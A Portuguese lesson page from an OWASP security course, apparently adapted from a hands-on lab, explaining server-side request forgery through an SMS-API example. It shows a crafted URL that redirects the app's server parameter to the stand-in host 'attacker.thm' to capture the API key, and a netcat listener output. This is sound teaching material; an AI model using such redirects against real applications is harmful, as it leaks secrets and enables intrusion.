---
tipo: curso
notion_id: 1c3b843c69aa81c2b9fbdd3796a208af
fonte_url: https://app.notion.com/p/1c3b843c69aa81c2b9fbdd3796a208af
titulo_original: Server-Side Request Forgery (SSRF)
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- OWASP
- Tópicos
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:39:22.927Z'
tags:
- area/seguranca-de-aplicacoes-e-produtos
- tipo/curso
- origem/gds-defence
- tema/seguranca-web
- estudo/aula
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/OWASP/Tópicos/Server-Side Request Forgery (SSRF) 1c3b843c69aa81c2b9fbdd3796a208af.md
cobertura_conteudo: completa
responsavel: gds_area_08
estado_pendencia: sem_pendencias_identificadas
pendencias: []
notion_ids_associados:
- 1c3b843c69aa818b85d9cc8216d82517
- 1c3b843c69aa81f4bdd6c5bcf3523131
fontes_associadas:
- https://app.notion.com/p/1c3b843c69aa818b85d9cc8216d82517
- https://app.notion.com/p/1c3b843c69aa81f4bdd6c5bcf3523131
caminhos_notion_associados:
- GDS Defence / Cursos / 30 Dias de CyberSec / OWASP Top 10
- GDS Defence / Conteúdo / Cursos / Cursos / Uma Semana de CyberSec / Dias / Básico de Pentest Web / OWASP Top 10
cursos_associados:
- 30 Dias de CyberSec
- Uma Semana de CyberSec
papel_estudo: aula
curso: OWASP
modulo: Aulas e materiais
---
# Server-Side Request Forgery (SSRF)

[[08 - Segurança de aplicações e produtos/Cursos/OWASP/00 - Curso - OWASP#Aulas e materiais|OWASP]]

Também em [[01 - Fundamentos de segurança/Cursos/30 Dias de CyberSec/00 - Curso - 30 Dias de CyberSec|30 Dias de CyberSec]] · [[01 - Fundamentos de segurança/Cursos/Uma Semana de CyberSec/00 - Curso - Uma Semana de CyberSec|Uma Semana de CyberSec]]

Assunto: Server-Side Request Forgery (SSRF)
Aula: 20
Status: Done
Tipo: Teórico

### SSRF (Server-Side Request Forgery)

Esse tipo de vulnerabilidade ocorre quando um atacante consegue forçar uma aplicação web a enviar requisições em seu nome para destinos arbitrários, controlando o conteúdo da requisição. As vulnerabilidades de **SSRF** geralmente surgem em implementações onde a aplicação web precisa usar serviços de terceiros.

### Exemplo de Funcionamento de SSRF

Imagine uma aplicação web que usa uma **API externa** para enviar notificações SMS aos seus clientes. Para cada mensagem de email, o site precisa fazer uma requisição web ao servidor do provedor de SMS, enviando o conteúdo da mensagem que deve ser enviada. Como o provedor de SMS cobra por mensagem, ele exige que você inclua uma **chave secreta** (API key), previamente atribuída a você, em cada requisição que faz à API. A chave API serve como um token de autenticação e permite ao provedor saber a quem cobrar por cada mensagem. O fluxo de funcionamento da aplicação seria algo assim:

![[99 - Anexos/GDS Defence/attachments/cceaa644-8621-42ef-8170-0c2b5c526300/image.png]]

### Vulnerabilidade SSRF

Ao observar o diagrama de funcionamento, fica claro onde está a vulnerabilidade. A aplicação expõe o parâmetro **server** aos usuários, que define o nome do servidor do provedor de SMS. Se o atacante quiser, ele pode simplesmente alterar o valor desse servidor para apontar para uma máquina que ele controla, e sua aplicação web encaminhará a requisição do SMS ao atacante em vez de enviá-la ao provedor. Como parte da mensagem encaminhada, o atacante obteria a **chave API**, permitindo que ele usasse o serviço de SMS para enviar mensagens à sua custa. Para conseguir isso, o atacante só precisaria fazer a seguinte requisição ao seu site:

```
https://www.mysite.com/sms?server=attacker.thm&msg=ABC
```

Isso faria com que a aplicação vulnerável fizesse uma requisição para:

```
https://attacker.thm/api/send?msg=ABC
```

### Capturando a Requisição com Netcat

O atacante poderia capturar o conteúdo da requisição usando o **Netcat**:

```
AttackBox
user@attackbox$ nc -lvp 80
Listening on 0.0.0.0 80
Connection received on 10.10.1.236 43830
GET /:8087/public-docs/123.pdf HTTP/1.1
Host: 10.10.10.11
User-Agent: PycURL/7.45.1 libcurl/7.83.1 OpenSSL/1.1.1q zlib/1.2.12 brotli/1.0.9 nghttp2/1.47.0
Accept: */*
```

### Impacto do SSRF

Este é um caso básico de SSRF. Embora não pareça tão assustador, o SSRF pode ser explorado para realizar muito mais do que apenas redirecionar requisições. Dependendo do cenário específico, o SSRF pode ser usado para:

- **Enumerar redes internas**, incluindo endereços IP e portas.
- **Abusar de relações de confiança entre servidores** e ganhar acesso a serviços restritos.
- **Interagir com serviços não-HTTP** para obter execução remota de código (RCE).

### Exemplo Prático

Vamos dar uma olhada rápida em como o SSRF pode ser utilizado para abusar de relações de confiança.

Acesse **http://MACHINE_IP:8087/**, onde você encontrará uma aplicação web simples. Após explorar um pouco, você verá uma área de administração, que será nosso principal objetivo. Siga as instruções das perguntas a seguir para ganhar acesso à área restrita do site!
